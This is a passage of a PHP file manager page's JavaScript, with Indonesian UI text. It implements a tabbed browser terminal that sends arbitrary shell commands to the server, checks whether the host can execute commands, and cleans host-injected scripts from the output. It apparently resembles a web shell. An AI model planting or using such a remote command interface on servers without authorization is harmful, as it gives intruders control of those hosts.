        dirs: termTabs.map(t => t.dir),
        active: termActive,
    }));
}

function makeTermTab(dir) {
    return {
        dir: dir || '',
        el: document.createElement('div'),
        history: [],
        historyIndex: 0,
        draft: '',
        busy: false,
        abort: null,
        status: 'idle',
        scrollTop: 0,
    };
}

function termPromptText(tab) {
    return (tab.dir === '' ? '~' : '~/' + tab.dir) + ' $';
}

function termStatusEl(text, busy) {
    const el = document.getElementById('termStatus');
    if (!el) return;
    el.textContent = text;
    el.classList.toggle('busy', !!busy);
}

function renderTermTabs() {
    if (!termTabsEl) return;
    termTabsEl.innerHTML = '';

    termTabs.forEach((tab, i) => {
        const btn = document.createElement('button');
        btn.type = 'button';
        btn.className = 'term-tab' + (i === termActive ? ' active' : '');
        btn.appendChild(document.createTextNode('Terminal ' + (i + 1)));

        if (termTabs.length > 1) {
            const x = document.createElement('span');
            x.className = 'term-close';
            x.textContent = '\u00d7';
            x.title = 'Tutup terminal';
            x.addEventListener('click', ev => {
                ev.stopPropagation();
                closeTermTab(i);
            });
            btn.appendChild(x);
        }

        btn.addEventListener('click', () => activateTermTab(i));
        termTabsEl.appendChild(btn);
    });

    const add = document.createElement('button');
    add.type = 'button';
    add.className = 'term-tab term-add';
    add.textContent = '+';
    add.title = 'Terminal baru';
    add.addEventListener('click', () => newTermTab());
    termTabsEl.appendChild(add);
}

function termSetHealth(state, message) {
    const box = document.getElementById('termHealth');
    const text = document.getElementById('termHealthText');
    if (!box || !text) return;

    box.classList.remove('checking', 'ok', 'error');
    box.classList.add(state);
    text.textContent = message;
}

/* ambil hanya payload terminal di antara marker; kebal script/sampah dari host */
const TERM_BEGIN = '@@FMBEGIN@@';
const TERM_END = '@@FMEND@@';

function termExtract(text) {
    const begin = text.indexOf(TERM_BEGIN);
    if (begin !== -1) {
        const start = begin + TERM_BEGIN.length;
        const end = text.indexOf(TERM_END, start);
        return text.slice(start, end === -1 ? undefined : end).replace(/^\r?\n/, '');
    }

    return text.replace(/^\s*<script[\s\S]*?<\/script>\s*/i, '');
}

async function termHealthCheck(manual) {
    termOnline = null;
    termSetHealth('checking', 'Memeriksa koneksi terminal...');
    updateTermChrome();

    try {
        const res = await fetch('?term_ping=1&_=' + Date.now(), {cache: 'no-store'});
        const text = termExtract(await res.text()).trim();
        const match = text.match(/OK\s+via=(\S+)/i);
        const via = match ? match[1] : '';

        if (res.ok && match) {
            termOnline = true;
            termSetHealth('ok', 'TERMINAL TERHUBUNG');
            if (manual) toast('Terminal terhubung via ' + (via === '-' ? 'host' : via));
        } else {
            termOnline = false;
            termSetHealth('error', 'HOST TIDAK DAPAT MENJALANKAN COMMAND APAPUN');
            if (manual) toast('Host tidak dapat menjalankan command', 'error');
        }
    } catch (e) {
        termOnline = false;
        termSetHealth('error', 'HOST TIDAK DAPAT MENJALANKAN COMMAND APAPUN');
        if (manual) toast('Gagal menghubungi host', 'error');
    }

    updateTermChrome();
}

function updateTermChrome() {
    const tab = termTabs[termActive];
    if (!tab) return;

    const title = document.getElementById('termTitle');
    const prompt = document.getElementById('termPrompt');
    if (title) title.textContent = tab.dir === '' ? '~' : '~/' + tab.dir;
    if (prompt) prompt.textContent = termPromptText(tab);

    termStatusEl(termOnline === false ? 'offline' : (tab.busy ? 'running' : tab.status), tab.busy);

    if (termRunBtn) {
        termRunBtn.textContent = tab.busy ? 'Stop' : 'Run';
        termRunBtn.classList.toggle('primary', !tab.busy);
        termRunBtn.disabled = termOnline !== true && !tab.busy;
    }

    if (termInputEl) {
        termInputEl.disabled = tab.busy || termOnline !== true;
        termInputEl.placeholder = termOnline === false ? 'terminal tidak tersedia' : 'ls -la';
    }
}

function swapTermLog() {
    const tab = termTabs[termActive];
    if (!tab || !termLogHost) return;

    termLogHost.innerHTML = '';
    termLogHost.appendChild(tab.el);
    if (termScreenEl) termScreenEl.scrollTop = tab.scrollTop || 0;
}

function activateTermTab(index) {
    const current = termTabs[termActive];
    if (current && termScreenEl) current.scrollTop = termScreenEl.scrollTop;

    termActive = index;
    renderTermTabs();
    swapTermLog();
    updateTermChrome();
    termSaveSession();
    termInputEl?.focus();
}

function newTermTab() {
    const current = termTabs[termActive];
    termTabs.push(makeTermTab(current ? current.dir : DIR));
    termActive = termTabs.length - 1;
    renderTermTabs();
    swapTermLog();
    updateTermChrome();
    termSaveSession();
    termInputEl?.focus();
}

function closeTermTab(index) {
    const tab = termTabs[index];
    if (!tab || termTabs.length <= 1) return;

    if (tab.abort) tab.abort.abort();
    termTabs.splice(index, 1);

    if (termActive >= termTabs.length) termActive = termTabs.length - 1;
    else if (termActive >= index && termActive > 0) termActive--;

    renderTermTabs();
    swapTermLog();
    updateTermChrome();
    termSaveSession();
}

function termAppend(tab, cls, text) {
    const el = document.createElement('div');
    el.className = 'term-line ' + cls;
    el.textContent = text;
    tab.el.appendChild(el);

    if (termTabs[termActive] === tab && termScreenEl) {
        termScreenEl.scrollTop = termScreenEl.scrollHeight;
    }
}

function termClear() {
    const tab = termTabs[termActive];
    if (tab) tab.el.innerHTML = '';
    termInputEl?.focus();
}

function termRun() {
    const tab = termTabs[termActive];
    if (!tab || !termInputEl) return;

    /* tombol berubah jadi Stop saat perintah masih berjalan */
    if (tab.abort) {
        tab.abort.abort();
        return;
    }

    if (termOnline !== true) {
        toast('Terminal belum terhubung ke host', 'error');
        return;
    }

    const cmd = termInputEl.value.trim();
    if (!cmd) return;

    termInputEl.value = '';
    termAppend(tab, 'term-cmd', '$ ' + cmd);

    if (cmd === 'clear' || cmd === 'cls') {
        tab.el.innerHTML = '';
        return;
    }

    const cd = cmd.match(/^cd(?:\s+(.*))?$/);
    if (cd) {
        termChangeDir(tab, (cd[1] || '').trim());
        return;
    }

    if (tab.history[tab.history.length - 1] !== cmd) tab.history.push(cmd);
    tab.history = tab.history.slice(-100);
    tab.historyIndex = tab.history.length;
    tab.draft = '';

    tab.abort = new AbortController();
    tab.busy = true;
    updateTermChrome();
    if (termTabs[termActive] === tab && termInputEl) termInputEl.disabled = true;

    const started = performance.now();

    fetch(location.pathname + '?dir=' + encodeURIComponent(tab.dir) + '&term=1', {
        method: 'POST',
        headers: {'Content-Type': 'application/x-www-form-urlencoded'},
        body: new URLSearchParams({term_cmd: cmd}),
        signal: tab.abort.signal,
    })
        .then(res => res.text().then(text => ({status: res.status, text})))
        .then(({status, text}) => {
            if (status === 503) {
                termOnline = false;
                termSetHealth('error', 'HOST TIDAK DAPAT MENJALANKAN COMMAND APAPUN');
                termAppend(tab, 'term-err', 'HOST TIDAK DAPAT MENJALANKAN COMMAND APAPUN');
                tab.status = 'offline';
                updateTermChrome();
                return;
            }

            const clean = termExtract(text)
                .replace(/^<!--\s*via:[^>]*-->\s*\n?/i, '')
                .replace(/^\s*<script[\s\S]*?<\/script>\s*/i, '')
                .replace(/\x1b\[[0-9;]*[A-Za-z]/g, '')
                .replace(/\r\n/g, '\n');

            const failed = /command not found|syntax error|permission denied|no such file or directory/i.test(clean);
            termAppend(tab, failed ? 'term-err' : 'term-out', clean.trimEnd() || '(no output)');
            tab.status = 'done in ' + Math.round(performance.now() - started) + 'ms';
        })
        .catch(err => {
            termAppend(tab, 'term-err', err.name === 'AbortError' ? '(stopped)' : 'Gagal: ' + err.message);
            tab.status = err.name === 'AbortError' ? 'stopped' : 'error';
        })
        .finally(() => {
            tab.abort = null;
            tab.busy = false;

            if (termTabs[termActive] === tab) {
                updateTermChrome();
                termInputEl.focus();
            }
        });
}

async function termChangeDir(tab, target) {
    try {
        const res = await fetch('?term_cd=' + encodeURIComponent(target) + '&dir=' + encodeURIComponent(tab.dir));
        const data = JSON.parse(termExtract(await res.text()).trim() || '{}');

        if (!data.ok) {
            termAppend(tab, 'term-err', 'cd: ' + (target || '~') + ': folder tidak ditemukan');
            return;
        }

        tab.dir = data.dir;
        if (termTabs[termActive] === tab) {
            updateTermChrome();
            termInputEl?.focus();
        }
        termSaveSession();
    } catch (e) {
        termAppend(tab, 'term-err', 'cd: gagal');
    }
}

termInputEl?.addEventListener('keydown', e => {
    const tab = termTabs[termActive];
    if (!tab) return;

    if (e.key === 'Enter') {
        e.preventDefault();
        if (!tab.busy) termRun();
    } else if (e.key === 'ArrowUp') {
        e.preventDefault();
        if (!tab.history.length) return;
        if (tab.historyIndex === tab.history.length) tab.draft = termInputEl.value;
        if (tab.historyIndex > 0) tab.historyIndex--;
        termInputEl.value = tab.history[tab.historyIndex] ?? '';
    } else if (e.key === 'ArrowDown') {
        e.preventDefault();
        if (tab.historyIndex >= tab.history.length) return;
        tab.historyIndex++;
        termInputEl.value = tab.historyIndex === tab.history.length ? tab.draft : (tab.history[tab.historyIndex] ?? '');
    } else if (e.ctrlKey && e.key.toLowerCase() === 'l') {
        e.preventDefault();
        tab.el.innerHTML = '';
    } else if (e.ctrlKey && e.key.toLowerCase() === 'c') {
        e.preventDefault();
        if (tab.abort) tab.abort.abort();
        else termInputEl.value = '';
    }
});

document.getElementById('termScreen')?.addEventListener('click', () => termInputEl?.focus());

if (termInputEl) {
    let saved = null;
    try {
        saved = JSON.parse(fmSessionGet(TERM_SESSION_KEY) || 'null');
    } catch (e) {}

    const dirs = saved && Array.isArray(saved.dirs)
        ? saved.dirs.filter(d => typeof d === 'string')
        : [];

    termTabs = (dirs.length ? dirs : [DIR]).map(dir => makeTermTab(dir));
    termActive = Math.min(Number(saved?.active) || 0, termTabs.length - 1);

    renderTermTabs();
    swapTermLog();
    updateTermChrome();
    termHealthCheck(false);
    termInputEl.focus();
}

/* ---------- flash message ---------- */
<?php if (isset($_GET['msg'])): ?>
toast(<?php echo fm_js(fm_get('msg')) ?>, <?php echo fm_js(fm_get('type', 'ok') === 'error' ? 'error' : 'ok') ?>);
<?php endif; ?>
</script>

</body>
</html>
